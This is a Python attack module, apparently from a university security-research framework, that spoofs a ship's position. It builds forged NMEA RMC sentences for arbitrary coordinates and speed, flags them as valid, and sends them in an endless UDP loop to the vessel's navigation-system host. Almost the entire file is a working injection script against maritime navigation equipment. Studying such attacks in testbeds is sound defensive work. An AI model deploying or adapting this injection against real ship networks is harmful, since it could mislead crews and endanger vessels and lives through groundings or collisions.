# Implemented by Lucas Moura, Universidade Federal de Itajubá, 2025.
# Updated for precise floating-point coordinates.

import asyncio
import socket
import pynmea2

from attacks import Attack, AttackNumberParameter
from settings import NMEA_HOST, NMEA_PORT, LISTEN_INTERFACE

class ShipPositionAttack(Attack):
    def __init__(self):
        super().__init__('ship_position', 'Ship Position', 'Moves the Ship to an arbitrary precise location in the INS', [
            AttackNumberParameter('latitude', 'Latitude (decimal degrees)', True, min=-90, max=90, default=44.3676, step=0.0001),
            AttackNumberParameter('longitude', 'Longitude (decimal degrees)', True, min=-180, max=180, default=8.9348, step=0.0001),
            AttackNumberParameter('sog', 'Speed Over Ground (knots)', default=10.0, min=0, max=100.0),
            AttackNumberParameter('injection_hz', 'Frequency of the packets injection', default = 1.0, min=0.1, max=10.0),
        ])
        
    def _dec_to_nmea_lat(self, lat: float):
        dir_ind = 'N' if lat >= 0 else 'S'
        lat_abs = abs(lat)
        degrees = int(lat_abs)
        minutes = (lat_abs - degrees) * 60.0
        # Format DDMM.mmmm
        return f"{degrees:02d}{minutes:07.4f}", dir_ind

    def _dec_to_nmea_lon(self, lon: float):
        dir_ind = 'E' if lon >= 0 else 'W'
        lon_abs = abs(lon)
        degrees = int(lon_abs)
        minutes = (lon_abs - degrees) * 60.0
        # Format DDDMM.mmmm
        return f"{degrees:03d}{minutes:07.4f}", dir_ind

    async def run(self, latitude: float, longitude: float, sog: float = 10.0, injection_hz: float = 1.0):
      loop = asyncio.get_running_loop()
      interval = 1.0 / injection_hz
      
      lat_str, lat_dir = self._dec_to_nmea_lat(float(latitude))
      lon_str, lon_dir = self._dec_to_nmea_lon(float(longitude))
      
      with socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP) as sock:
        sock.setblocking(False)
        sock.bind((LISTEN_INTERFACE, 0))
        
        while True:
          # Construction d'une phrase RMC (Recommended Minimum Navigation Information) précise
          sentence = pynmea2.RMC('GP','RMC', [
              '000000.00',   # Timestamp UTC
              'A',           # Status: A = Valid, V = Warning
              lat_str,       # Latitude convertie au format NMEA
              lat_dir,       # N ou S
              lon_str,       # Longitude convertie au format NMEA
              lon_dir,       # E ou W
              str(sog),      # Vitesse en nœuds (Speed Over Ground)
              '0.0',         # Cap vrai (True Course)
              '010199',      # Date
              '',            # Variation magnétique
              '',            # Direction variation
              'A'            # Mode Indicator
          ])
          
          sentence_bytes = sentence.render(checksum=True, dollar=True, newline=True).encode('ascii')
          
          await loop.sock_sendto(sock, sentence_bytes, (NMEA_HOST.exploded, NMEA_PORT))
          self.logger.debug(f"Injected position -> Lat: {latitude} ({lat_str} {lat_dir}), Lon: {longitude} ({lon_str} {lon_dir})")
          
          await asyncio.sleep(interval)